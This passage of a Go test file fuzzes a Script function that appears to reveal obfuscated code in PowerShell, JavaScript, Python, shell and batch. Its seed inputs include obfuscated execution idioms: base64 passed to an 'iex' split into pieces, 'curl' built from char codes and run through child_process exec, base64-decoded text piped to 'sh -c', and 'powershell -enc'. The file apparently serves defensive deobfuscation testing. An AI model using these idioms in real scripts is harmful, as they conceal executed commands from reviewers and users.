		0: "", Base64: "in Base64", Base64 | Gzip: "in Base64 and packed", Base64 | Gzip | Pieces: "in Base64, packed and in pieces", Letters: "as numbers of letters",
	} {
		if got := how.String(); got != want {
			t.Errorf("got %q, want %q", got, want)
		}
	}
}

func FuzzReveal(f *testing.F) {
	for _, s := range []string{
		"$c = '" + in64(runs) + "'\n& ('ie' + 'x') ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($c)))",
		"iex (-join ((1..3) | % { [char]($_ -bxor 35) })) -replace 'a','b' -f 'c' <# #> @'\na\n'@ \"$a$(b)${c}\" -split ','",
		"[string]$a = 'a'; $a[0..2] += \"`n\"; foreach ($b in $a) { gv a } function c($d) { return $d }",
		"var s = String.fromCharCode(99,117,114,108); require('child_' + 'process')['ex' + 'ec'](s); /a[/]/g",
		"for (const a of [1]) { a += `b${c}` } (a, b) => a ? b : 'c'; function d(e) { return e.split('').reverse().join('') } d('ab')",
		"from a import b as c\ndef d(e):\n  for f in e:\n    g += chr(f ^ 3)\n  return f'{g}' % (1, 2)\n'a'[::-1]; [x for x in 'ab']; lambda y: y",
		"a=cu; $a''rl <<E | sh -c \"$(echo `b` | base64 -d)\"\nE\n<<< a $'\\x61' ${b} > c",
		"set a=b\n%a:~1,2% ^a!a:b=c!^\npowershell -enc " + wide(runs),
	} {
		for of := range uint8(6) {
			f.Add([]byte(s), of)
		}
	}
	f.Fuzz(func(t *testing.T, code []byte, of uint8) {
		if len(code) > 20_000 {
			return
		}
		lines := bytes.Count(code, []byte("\n")) + 1
		r := Script(context.Background(), code, []string{"PowerShell", "JavaScript", "Python", "Shell", "Windows batch", ""}[of%6])
		size := 0
		for _, one := range r.Texts {
			if size += len(one.Code); one.Line < 1 || one.Line > lines {
				t.Errorf("line %d of %d: %q", one.Line, lines, one.Code)
			}
		}
		if size > maxAll+maxText || r.Closed < 0 || r.Closed > lines {
			t.Errorf("%d bytes, closed %d", size, r.Closed)
		}
	})
}
